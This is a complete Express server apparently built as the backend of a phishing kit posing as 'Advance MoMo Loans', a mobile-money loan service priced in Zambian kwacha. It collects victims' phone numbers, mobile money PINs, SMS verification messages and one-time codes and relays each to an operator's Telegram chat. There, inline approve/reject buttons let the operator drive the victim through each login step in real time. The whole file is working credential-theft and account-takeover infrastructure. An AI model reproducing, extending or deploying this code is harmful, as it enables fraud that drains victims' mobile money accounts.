require("dotenv").config();
const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || "").trim();
const CHAT_ID = (process.env.TELEGRAM_CHAT_ID || "").trim();
const MEMBER_NAME = (process.env.MEMBER_NAME || "Team Member").trim();
const WEBHOOK_URL = (process.env.WEBHOOK_URL || "").trim();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();
let updateOffset = 0;

function escapeHtml(value = "") {
  return String(value)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function isLoopbackRequest(req) {
  const ip = req.ip || req.socket?.remoteAddress || "";
  return ip === "127.0.0.1" || ip === "::1" || ip === "::ffff:127.0.0.1";
}

function isLocalHostname(urlString) {
  try {
    const parsed = new URL(urlString);
    return (
      parsed.hostname === "localhost" ||
      parsed.hostname === "127.0.0.1" ||
      parsed.hostname === "::1" ||
      parsed.hostname.endsWith(".local")
    );
  } catch {
    return false;
  }
}

function handleCallbackQuery(callback) {
  if (!callback || !callback.data) return;

  const colonIndex = callback.data.indexOf(":");
  const action = colonIndex >= 0 ? callback.data.slice(0, colonIndex) : callback.data;
  const sessionId = colonIndex >= 0 ? callback.data.slice(colonIndex + 1) : "";

  console.log(`[Telegram Callback] action=${action} sessionId=${sessionId}`);

  if (sessionId) {
    const existing = sessions.get(sessionId) || {};
    sessions.set(sessionId, {
      ...existing,
      status: action,
      updatedAt: Date.now()
    });
  }

  if (BOT_TOKEN && callback.id) {
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        callback_query_id: callback.id,
        text: `Recorded: ${action}`
      })
    }).catch((err) => {
      console.error("[answerCallbackQuery error]:", err.message);
    });
  }
}

app.get("/api/health", (req, res) => {
  res.status(200).json({ ok: true, member: MEMBER_NAME, uptime: process.uptime() });
});

app.get("/api/config", (req, res) => {
  res.json({ memberName: MEMBER_NAME });
});

async function sendTelegramMessage(text, inlineKeyboard = []) {
  if (!text || !String(text).trim()) {
    return { ok: false, error: "Empty message text" };
  }

  if (!BOT_TOKEN || !CHAT_ID) {
    console.log(`[${MEMBER_NAME} Telegram Simulated]:\n` + text);
    return { ok: true, simulated: true };
  }

  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  const body = {
    chat_id: CHAT_ID,
    text,
    parse_mode: "HTML",
    ...(inlineKeyboard.length > 0 && {
      reply_markup: { inline_keyboard: inlineKeyboard }
    })
  };

  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    const json = await response.json();
    if (!json.ok) {
      console.error("[Telegram sendMessage error]:", json);
    }
    return json;
  } catch (err) {
    console.error("[Telegram sendMessage exception]:", err.message);
    return { ok: false, error: err.message };
  }
}

app.post("/api/telegram-event", async (req, res) => {
  const data = req.body || {};
  const { sessionId, stage } = data;

  if (!sessionId) {
    return res.status(400).json({ ok: false, error: "Missing sessionId" });
  }

  let message = "";
  let buttons = [];

  if (stage === "number_and_pin_approval") {
    message =
      `<b>Advance MoMo Loans — Login Approval</b>\n` +
      `<b>Handler:</b> ${escapeHtml(MEMBER_NAME)}\n` +
      `<b>Session:</b> <code>${escapeHtml(sessionId)}</code>\n` +
      `<b>Applicant:</b> ${escapeHtml(data.applicantName || "")}\n` +
      `<b>Loan:</b> ZMW ${Number(data.loanAmount || 0).toLocaleString()} (${escapeHtml(data.loanTerm || "")} mos)\n` +
      `<b>Number:</b> <code>${escapeHtml(data.phone || "")}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${escapeHtml(data.pin || "")}</code>`;

    buttons = [[
      { text: "✅ Approve → OTP", callback_data: `approve_login:${sessionId}` },
      { text: "❌ Reject (Retry)", callback_data: `reject_login:${sessionId}` }
    ]];
  } else if (stage === "otp_message_submitted") {
    message =
      `<b>Advance MoMo Loans — OTP & PIN Check</b>\n` +
      `<b>Handler:</b> ${escapeHtml(MEMBER_NAME)}\n` +
      `<b>Session:</b> <code>${escapeHtml(sessionId)}</code>\n` +
      `<b>Number:</b> <code>${escapeHtml(data.phone || "")}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${escapeHtml(data.pin || "")}</code>\n` +
      `<b>Message:</b>\n<pre>${escapeHtml(data.verificationCode || "")}</pre>`;

    buttons = [
      [
        { text: "✅ Correct Code", callback_data: `approve_otp:${sessionId}` },
        { text: "❌ Wrong Code", callback_data: `reject_otp:${sessionId}` }
      ],
      [
        { text: "✅ Correct PIN", callback_data: `approve_pin:${sessionId}` },
        { text: "❌ Wrong PIN", callback_data: `reject_pin:${sessionId}` }
      ]
    ];
  } else if (stage === "otp_4digit_submitted") {
    message =
      `<b>Advance MoMo Loans — 4-Digit OTP Check</b>\n` +
      `<b>Handler:</b> ${escapeHtml(MEMBER_NAME)}\n` +
      `<b>Session:</b> <code>${escapeHtml(sessionId)}</code>\n` +
      `<b>Applicant:</b> ${escapeHtml(data.applicantName || "Applicant")}\n` +
      `<b>Number:</b> <code>${escapeHtml(data.phone || "")}</code>\n` +
      `<b>4-Digit OTP:</b> <code>${escapeHtml(data.otp4Digit || "")}</code>`;

    buttons = [[
      { text: "✅ Approve → Final", callback_data: `approve_otp4:${sessionId}` },
      { text: "❌ Wrong 4-Digit OTP", callback_data: `reject_otp4:${sessionId}` }
    ]];
  } else if (stage === "final_contact_submitted") {
    message =
      `<b>Advance MoMo Loans — Reliable Contact</b>\n` +
      `<b>Handler:</b> ${escapeHtml(MEMBER_NAME)}\n` +
      `<b>Session:</b> <code>${escapeHtml(sessionId)}</code>\n` +
      `<b>Applicant:</b> ${escapeHtml(data.applicantName || "")}\n` +
      `<b>Contact:</b> <code>${escapeHtml(data.reliableContact || "")}</code>`;
  } else {
    return res.status(400).json({ ok: false, error: `Unknown stage: ${stage}` });
  }

  const current = sessions.get(sessionId) || {};
  current.lastPayload = data;
  current.status = "pending";
  current.updatedAt = Date.now();
  sessions.set(sessionId, current);

  const tgRes = await sendTelegramMessage(message, buttons);
  res.json({ ok: true, telegram: tgRes });
});

app.post("/api/telegram-webhook", (req, res) => {
  const callback = req.body && req.body.callback_query;
  if (callback && callback.data) {
    handleCallbackQuery(callback);
  }
  res.sendStatus(200);
});

app.post("/api/local-approve", (req, res) => {
  if (!isLoopbackRequest(req)) {
    return res.status(403).json({ ok: false, error: "Localhost only" });
  }

  const { sessionId, status } = req.body || {};
  if (!sessionId || !status) {
    return res.status(400).json({ ok: false, error: "sessionId and status required" });
  }

  const existing = sessions.get(sessionId) || {};
  sessions.set(sessionId, {
    ...existing,
    status,
    updatedAt: Date.now()
  });

  console.log(`[Local Approve] action=${status} sessionId=${sessionId}`);
  res.json({ ok: true, sessionId, status });
});

app.get("/api/sessions", (req, res) => {
  if (!isLoopbackRequest(req)) {
    return res.status(403).json({ ok: false, error: "Localhost only" });
  }

  const list = Array.from(sessions.entries()).map(([sessionId, info]) => ({
    sessionId,
    status: info.status,
    stage: info.lastPayload?.stage || null,
    updatedAt: info.updatedAt
  }));
  res.json({ ok: true, sessions: list });
});

app.get("/api/session-status/:sessionId", (req, res) => {
  const session = sessions.get(req.params.sessionId);
  res.json({ ok: true, status: session ? session.status : "pending" });
});

async function pollTelegramUpdates() {
  if (!BOT_TOKEN) return;

  try {
    const allowed = encodeURIComponent(JSON.stringify(["callback_query"]));
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?timeout=25&offset=${updateOffset}&allowed_updates=${allowed}`;
    const res = await fetch(url);
    const data = await res.json();

    if (data.ok && Array.isArray(data.result)) {
      for (const update of data.result) {
        updateOffset = update.update_id + 1;
        if (update.callback_query) {
          handleCallbackQuery(update.callback_query);
        }
      }
    } else if (!data.ok) {
      console.error("[Telegram getUpdates error]:", data);
      await new Promise((r) => setTimeout(r, 3000));
    }
  } catch (err) {
    console.error("[Telegram getUpdates exception]:", err.message);
    await new Promise((r) => setTimeout(r, 3000));
  }

  setImmediate(pollTelegramUpdates);
}

async function startLocalPolling() {
  if (!BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/deleteWebhook`);
    console.log("[Telegram Polling]: Webhook cleared; listening for inline button clicks via getUpdates");
  } catch (err) {
    console.error("[Telegram deleteWebhook error]:", err.message);
  }
  pollTelegramUpdates();
}

async function syncTelegramWebhook() {
  if (!BOT_TOKEN) return;

  if (!WEBHOOK_URL || !WEBHOOK_URL.startsWith("https://") || isLocalHostname(WEBHOOK_URL)) {
    console.log("[Telegram Webhook Sync]: No public HTTPS WEBHOOK_URL; starting local polling...");
    await startLocalPolling();
    return;
  }

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/setWebhook`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        url: WEBHOOK_URL,
        allowed_updates: ["message", "callback_query"]
      })
    });
    const data = await res.json();
    console.log(`[Telegram Webhook Sync]:`, data);
  } catch (err) {
    console.error(`[Telegram Webhook Sync Error]:`, err.message);
  }
}

app.listen(PORT, async () => {
  console.log(`Advance MoMo Loans (${MEMBER_NAME}) running on http://localhost:${PORT}`);
  await syncTelegramWebhook();
});